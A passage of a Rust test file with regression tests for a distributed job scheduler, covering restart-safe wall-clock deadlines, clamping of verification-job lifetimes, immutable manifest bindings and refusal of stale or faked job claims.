        device: vdev.clone(),
        host_id: vhost,
        binding_gen: 3,
        is_mac: false,
        can_verify: true,
        history_access: true,
    }));
    h2.heartbeat(&vdev, &[], 4);
    assert_eq!(h2.state.unified.graphs["g-r3-9"].status, GraphStatusProto::Paused);
    assert_ne!(h2.state.unified.jobs[&gbj.assignment_id].state, JobState::Assigned);
}

#[test]
fn astra_r3_p1_10_restart_safe_wall_clock_deadline_and_child_job_clamping() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.lead_bounds.max_duration_ms = 500;
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // Part A: Clamp child verification job grant, claim, and renewal to remaining command duration!
    let t0 = h.now;
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-10-a".into(),
        spec: Box::new(standalone_spec("t-r3-10a", "src/p10a.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r3-10a");
    // Advance 300 ms and complete -> NodeVerify assigned with remaining 200 ms ONLY!
    h.advance_ms(300);
    h.complete_and_stop(&a1, "man-10a", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-10a"))
        .unwrap()
        .clone();
    assert_eq!(vj.state, JobState::Assigned);
    assert_eq!(
        vj.expires_at,
        t0.mono_ms + 500,
        "child verification job TTL must be clamped to command deadline"
    );

    // Advance 201 ms (to t0 + 501 ms) and send Claim -> MUST be REFUSED with BudgetExceeded & sealed!
    h.advance_ms(201);
    let d_late_claim = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    assert_eq!(d_late_claim.refused.as_ref().map(|r| r.code), Some(ErrorCode::BudgetExceeded));
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::StopPending);
    assert!(d_late_claim.unified_actions.iter().any(|a| matches!(a, UnifiedAction::CancelJob { .. })));

    // Part B: Restart-safe wall-clock command deadline when process-local `mono_ms` resets to 0!
    h.now = Now { mono_ms: 10_000, wall_ms: t0.wall_ms + 10_000 };
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-10-b".into(),
        spec: Box::new(standalone_spec("t-r3-10b", "src/p10b.rs", 20, true)),
    });
    let b1 = h.start_active_attempt("t-r3-10b");
    let pb = h.state.unified.tasks["t-r3-10b"].parent_budget.clone();
    assert_eq!(h.state.unified.command_controls[&pb].deadline_wall_ms, t0.wall_ms + 10_500);

    // Home restarts: process-local `mono_ms` resets to 0, while `wall_ms` advances 501 ms past deadline!
    h.now = Now { mono_ms: 0, wall_ms: t0.wall_ms + 10_501 };
    h.apply_input(Input::Restarted);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-10b".into(),
        attempt: b1.attempt.clone(),
        request_id: String::new(),
        units: 1,
    });
    h.report_stopped(&b1);
    let rev = h.state.tasks["t-r3-10b"].rev;
    h.cmd(
        "op",
        Kind::ResolveTask(v1::ResolveTask {
            task: "t-r3-10b".into(),
            expected_rev: rev,
            resolution: v1::Resolution::Retry as i32,
        }),
    );
    h.heartbeat("r1", &[], 2);
    assert_eq!(
        h.state.tasks["t-r3-10b"].state,
        TaskState::Queued,
        "command expired by restart-safe wall-clock deadline MUST NOT be re-dispatched when mono_ms resets to 0"
    );
}

// ============================================================================
// 10. Astra Round-4 Compliance Regression Tests (2 P0 + 1 P1)
// ============================================================================

#[test]
fn astra_r4_p0_6_unbound_manifest_cannot_echo_to_succeed_and_immutable_binding() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // 1. Complete a task WITHOUT BindTaskManifest -> NodeVerify stays Queued (deferred, NEVER
    //    assigned!) and CANNOT reach Succeeded by echoing Complete.manifest!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r4-6-a".into(),
        spec: Box::new(standalone_spec("t-r4-6a", "src/p6r4a.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r4-6a");
    let r1 = h.state.attempts[&a1.attempt].runner.clone();
    let d_comp = h.msg(
        &r1,
        Body::Complete(v1::Complete {
            r#ref: Some(a1.clone()),
            last_chunk: 0,
            manifest: "unbound-manifest-digest".into(),
            cost_units: 2,
        }),
    );
    assert!(error_of(&d_comp).is_none());
    h.report_stopped(&a1);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r4-6a"))
        .unwrap()
        .clone();
    assert_eq!(vj.state, JobState::Queued, "NodeVerify must stay deferred without BindTaskManifest");
    assert!(vj.expected_result_commit.is_empty());
    assert_eq!(h.state.tasks["t-r4-6a"].state, TaskState::Verifying);

    // 2. Pre-bind immutable `(task, attempt, manifest, expected_result_commit)`:
    //    - mismatched Complete.manifest is REJECTED with VersionConflict!
    //    - re-binding to a different commit is REJECTED with IdReused!
    //    - matching Complete assigns NodeVerify, rejects echoing manifest as result_commit, and
    //      succeeds ONLY with the bound expected_result_commit!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r4-6-b".into(),
        spec: Box::new(standalone_spec("t-r4-6b", "src/p6r4b.rs", 20, false)),
    });
    let b1 = h.start_active_attempt("t-r4-6b");
    let rb = h.state.attempts[&b1.attempt].runner.clone();
    let d_bind = h.apply_input(Input::BindTaskManifest {
        task: "t-r4-6b".into(),
        attempt: b1.attempt.clone(),
        manifest: "man-good-digest".into(),
        expected_result_commit: "oid-real-commit-42".into(),
    });
    assert!(d_bind.refused.is_none());

    // Re-binding same attempt/manifest to a different commit is refused (immutable)!
    let d_rebind = h.apply_input(Input::BindTaskManifest {
        task: "t-r4-6b".into(),
        attempt: b1.attempt.clone(),
        manifest: "man-good-digest".into(),
        expected_result_commit: "oid-evil-commit".into(),
    });
    assert_eq!(d_rebind.refused.as_ref().map(|r| r.code), Some(ErrorCode::IdReused));

    // Mismatched Complete.manifest is rejected!
    let d_mismatch = h.msg(
        &rb,
        Body::Complete(v1::Complete {
            r#ref: Some(b1.clone()),
            last_chunk: 0,
            manifest: "man-wrong-digest".into(),
            cost_units: 2,
        }),
    );
    assert_eq!(error_of(&d_mismatch), Some(ErrorCode::VersionConflict));
    assert_eq!(h.state.tasks["t-r4-6b"].state, TaskState::Running);

    // Matching Complete assigns NodeVerify with expected_result_commit == "oid-real-commit-42"
    let d_ok_comp = h.msg(
        &rb,
        Body::Complete(v1::Complete {
            r#ref: Some(b1.clone()),
            last_chunk: 0,
            manifest: "man-good-digest".into(),
            cost_units: 2,
        }),
    );
    assert!(error_of(&d_ok_comp).is_none());
    h.report_stopped(&b1);
    let vjb = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r4-6b"))
        .unwrap()
        .clone();
    assert_eq!(vjb.state, JobState::Assigned);
    assert_eq!(vjb.expected_result_commit, "oid-real-commit-42");

    // Claim & try echoing Complete.manifest ("man-good-digest") as result_commit -> REJECTED!
    let vdev = Harness::id(&vjb.verifier_device);
    h.apply_input(Input::Job {
        from: vdev.clone(),
        assignment_id: vjb.assignment_id.clone(),
        job_gen: vjb.job_gen,
        message: JobMessage::Claim,
    });
    let d_echo = h.apply_input(Input::Job {
        from: vdev.clone(),
        assignment_id: vjb.assignment_id.clone(),
        job_gen: vjb.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"ok"),
                log_object_sha256: sha256(b"log"),
                result_commit: "man-good-digest".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 0,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert_eq!(d_echo.refused.as_ref().map(|r| r.code), Some(ErrorCode::InvalidMessage));
    assert_eq!(h.state.tasks["t-r4-6b"].state, TaskState::Verifying);

    // Report exact bound expected_result_commit -> Succeeded!
    let d_exact = h.apply_input(Input::Job {
        from: vdev,
        assignment_id: vjb.assignment_id.clone(),
        job_gen: vjb.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"ok"),
                log_object_sha256: sha256(b"log"),
                result_commit: "oid-real-commit-42".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 0,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert!(d_exact.refused.is_none());
    assert_eq!(h.state.tasks["t-r4-6b"].state, TaskState::Succeeded);
}

#[test]
fn astra_r4_p0_9_missing_indexed_second_attempt_blocks_job_issue_claim_and_reuse() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);

    // Produce a two-attempt task `[a1, a2]`: a1 expires & settles, a2 runs and completes on r1/r2.
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r4-9-sub".into(),
        spec: Box::new(standalone_spec("t-r4-9", "src/p9r4.rs", 25, true)),
    });
    let a1 = h.start_active_attempt("t-r4-9");
    h.advance_ms(h.state.ws().limits.lease_ttl_ms + 1);
    h.apply_input(Input::Tick);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-a1".into(),
        attempt: a1.attempt.clone(),
        request_id: String::new(),
        units: 1,
    });
    h.report_stopped(&a1);
    // Auto-retry #1 leases attempt a2!
    let a2 = h.start_active_attempt("t-r4-9");
    assert_ne!(a1.attempt, a2.attempt);

    // Part A (Issue): Complete a2 WITHOUT binding yet so NodeVerify stays Queued; then remove a2
    // from `state.attempts` (keeping a1 intact AND keeping a2 indexed in `task_attempts`!) and
    // verify NodeVerify is NOT assigned even after binding!
    let r2_exec = h.state.attempts[&a2.attempt].runner.clone();
    h.apply_input(Input::BindTaskManifest {
        task: "t-r4-9".into(),
        attempt: a2.attempt.clone(),
        manifest: "man-r4-9".into(),
        expected_result_commit: "commit-r4-9".into(),
    });
    let d_c2 = h.msg(
        &r2_exec,
        Body::Complete(v1::Complete {
            r#ref: Some(a2.clone()),
            last_chunk: 0,
            manifest: "man-r4-9".into(),
            cost_units: 2,
        }),
    );
    assert!(error_of(&d_c2).is_none());
    // Before reporting Stopped on a2, clone state to test BOTH Issue (Part A) and Claim (Part B)!
    let mut state_issue = h.state.clone();
    // In `state_issue`: finish Stopped via normal path first? No: a2 is still unproven so NodeVerify
    // is Queued! Remove a2 from `attempts` (leaving a2 indexed in `task_attempts`!) AND clear
    // unproven so only missing attempt provenance can block `assign`!
    state_issue.tasks.get_mut("t-r4-9").unwrap().unproven.clear();
    state_issue.attempts.remove(&a2.attempt);
    assert!(state_issue.attempts.contains_key(&a1.attempt));
    assert!(state_issue.task_attempts["t-r4-9"].contains(&a2.attempt));
    let vj_id = state_issue
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r4-9"))
        .unwrap()
        .assignment_id
        .clone();
    let d_tick = state_issue.decide(&Input::Tick, h.now);
    apply(&mut state_issue, &d_tick);
    assert_eq!(
        state_issue.unified.jobs[&vj_id].state,
        JobState::Queued,
        "missing indexed second attempt MUST block NodeVerify issue (no silent filter_map!)"
    );

    // Part B (`Claim`): Let a2 stop normally so NodeVerify IS assigned; THEN remove a2 from
    // `state.attempts` (leaving a1 intact & a2 indexed in `task_attempts`) and send `Claim` ->
    // MUST be rejected with StaleLease and sealed!
    h.report_stopped(&a2);
    let vj_assigned = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r4-9"))
        .unwrap()
        .clone();
    assert_eq!(vj_assigned.state, JobState::Assigned);
    h.state.attempts.remove(&a2.attempt);
    assert!(h.state.attempts.contains_key(&a1.attempt));
    assert!(h.state.task_attempts["t-r4-9"].contains(&a2.attempt));
    let d_claim = h.apply_input(Input::Job {
        from: Harness::id(&vj_assigned.verifier_device),
        assignment_id: vj_assigned.assignment_id.clone(),
        job_gen: vj_assigned.job_gen,
        message: JobMessage::Claim,
    });
    assert_eq!(
        d_claim.refused.as_ref().map(|r| r.code),
        Some(ErrorCode::StaleLease),
        "missing indexed second attempt MUST reject Claim and seal assignment"
    );
    assert_eq!(h.state.unified.jobs[&vj_assigned.assignment_id].state, JobState::StopPending);
}

#[test]
fn astra_r5_p0_6_manifest_bindings_are_immutable_across_attempts() {
    for bind_first in [false, true] {
        let mut h = Harness::new(vec![dev("op", &all_roles()), dev("r1", &[Role::Read, Role::Execute])]);
        h.configure_policy_and_repo(default_policy(&["r1"]), "r1");
        h.bind_host("r1", "h1", false, true);
        h.heartbeat("r1", &[], 1);
        let task = "t-r5-6";
        let d = h.apply_input(Input::SubmitTask {
            from: Harness::id("op"),
            command_id: "r5-6-bind".into(),
            spec: Box::new(standalone_spec(task, "src/p6r5.rs", 20, true)),
        });
        assert!(d.refused.is_none(), "{d:?}");
        let a1 = h.state.tasks[task].active_attempt.clone().unwrap();
        let bind = |attempt: &str, manifest: &str, commit: &str| Input::BindTaskManifest {
            task: task.into(),
            attempt: attempt.into(),
            manifest: manifest.into(),
            expected_result_commit: commit.into(),
        };
        if bind_first {
            assert!(h.apply_input(bind(&a1, "M1", "C1")).refused.is_none());
        }
        let expires_at = h.state.attempts[&a1].expires_at;
        h.advance_ms(expires_at - h.now.mono_ms);
        h.apply_input(Input::Tick);
        assert_eq!(h.state.attempts[&a1].closed, Some(CloseReason::Expired));
        h.heartbeat("r1", &[], 1);
        let a2 = h.start_active_attempt(task).attempt;
        assert_ne!(a1, a2);
        assert!(h.apply_input(bind(&a2, "M2", "C2")).refused.is_none());

        let late = h.apply_input(bind(&a1, "M1", "C1"));
        if bind_first {
            assert!(late.refused.is_none(), "{late:?}");
            let different = h.apply_input(bind(&a1, "M1", "C1_alt"));
            assert_eq!(different.refused.map(|r| r.code), Some(ErrorCode::IdReused));
        } else {
            assert_eq!(late.refused.map(|r| r.code), Some(ErrorCode::StaleLease));
        }
        let rebind = h.apply_input(bind(&a2, "M2", "C2_alt"));
        assert_eq!(rebind.refused.map(|r| r.code), Some(ErrorCode::IdReused));
        assert!(h.apply_input(bind(&a2, "M2", "C2")).refused.is_none());
        let ext = &h.state.unified.tasks[task];
        assert_eq!(ext.bound_attempt, a2);
        assert_eq!(ext.bound_manifest, "M2");
        assert_eq!(ext.expected_result_commit, "C2");
    }
}

#[test]
fn astra_r4_p1_10_legacy_zero_wall_clock_after_restart_pauses_never_uncapped() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.lead_bounds.max_duration_ms = 500;
    pol.verify_job_budget_units = 5;
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);

    // Start a 500 ms task at mono = 10_000, wall = t0_wall + 10_000
    let t0_wall = h.now.wall_ms;
    h.now = Now { mono_ms: 10_000, wall_ms: t0_wall + 10_000 };
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r4-10-leg".into(),
        spec: Box::new(standalone_spec("t-r4-10", "src/p10r4.rs", 20, true)),
    });
    let a1 = h.start_active_attempt("t-r4-10");
    let pb = h.state.unified.tasks["t-r4-10"].parent_budget.clone();

    // Simulate legacy persisted CommandControlState with ZERO wall-clock fields (`started_at_wall_ms = 0`,
    // `deadline_wall_ms = 0`) and `started_at_mono_ms = 10_000`!
    let ctrl = h.state.unified.command_controls.get_mut(&pb).unwrap();
    ctrl.started_at_home_epoch = None;
    ctrl.started_at_wall_ms = 0;
    ctrl.deadline_wall_ms = 0;

    // Home restarts: `mono_ms` resets to 0 (< `started_at_mono_ms = 10_000`) at +501 ms wall time!
    h.now = Now { mono_ms: 0, wall_ms: t0_wall + 10_501 };
    h.apply_input(Input::Restarted);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-r4-10".into(),
        attempt: a1.attempt.clone(),
        request_id: String::new(),
        units: 1,
    });
    h.report_stopped(&a1);
    let rev = h.state.tasks["t-r4-10"].rev;
    h.cmd(
        "op",
        Kind::ResolveTask(v1::ResolveTask {
            task: "t-r4-10".into(),
            expected_rev: rev,
            resolution: v1::Resolution::Retry as i32,
        }),
    );
    h.heartbeat("r1", &[], 2);
    assert_eq!(
        h.state.tasks["t-r4-10"].state,
        TaskState::Queued,
        "legacy zero-wall-clock command after restart MUST stay Queued (UnknownAfterRestartPaused), NEVER treated as Uncapped!"
    );
    h.advance_ms(10_000);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);
    assert_eq!(h.state.tasks["t-r4-10"].state, TaskState::Queued);
    assert!(h.state.tasks["t-r4-10"].active_attempt.is_none());

    // Also verify a child verification job under a legacy zero-wall-clock control refuses Claim
    // with ResultUnknown and seals once `mono_ms < started_at_mono_ms`!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r4-10-j".into(),
        spec: Box::new(standalone_spec("t-r4-10j", "src/p10r4j.rs", 20, false)),
    });
    let ja1 = h.start_active_attempt("t-r4-10j");
    h.complete_and_stop(&ja1, "man-10j", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r4-10j"))
        .unwrap()
        .clone();
    assert_eq!(vj.state, JobState::Assigned);
    let pbj = h.state.unified.tasks["t-r4-10j"].parent_budget.clone();
    let epoch = h.state.ws().epoch;
    let ctrlj = h.state.unified.command_controls.get_mut(&pbj).unwrap();
    assert_eq!(ctrlj.started_at_home_epoch, Some(epoch));
    ctrlj.started_at_wall_ms = 0;
    ctrlj.deadline_wall_ms = 0;
    // Drop mono_ms below started_at_mono_ms while keeping job assigned
    h.now = Now { mono_ms: 100, wall_ms: h.now.wall_ms + 501 };
    let claim = Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    };
    let d_claim = h.apply_input(claim.clone());
    assert_eq!(d_claim.refused.as_ref().map(|r| r.code), Some(ErrorCode::ResultUnknown));
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::StopPending);

    // A clean release queues a replacement in the new Home epoch. It must receive no grant.
    h.now.mono_ms = 0;
    h.apply_input(Input::Restarted);
    let release = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Release { evidence: ProcessEvidence::NeverStarted },
    });
    assert!(release.refused.is_none(), "{release:?}");
    let replacement =
        h.state.unified.jobs.values().find(|j| j.job_id == vj.job_id && j.job_gen > vj.job_gen).unwrap();
    assert_eq!(replacement.state, JobState::Queued);
    let replacement_id = replacement.assignment_id.clone();
    h.advance_ms(10_000);
    for device in ["r1", "r2"] {
        let heartbeat = h.heartbeat(device, &[], 2);
        assert!(!heartbeat.unified_actions.iter().any(|a| matches!(a, UnifiedAction::LeaseJob { .. })));
    }
    assert_eq!(h.state.tasks["t-r4-10"].state, TaskState::Queued);
    assert_eq!(h.state.unified.jobs[&replacement_id].state, JobState::Queued);
    assert!(!h.state.unified.budget.allowances.contains_key(&replacement_id));
    assert_eq!(h.apply_input(claim).refused.map(|r| r.code), Some(ErrorCode::StaleLease));
}
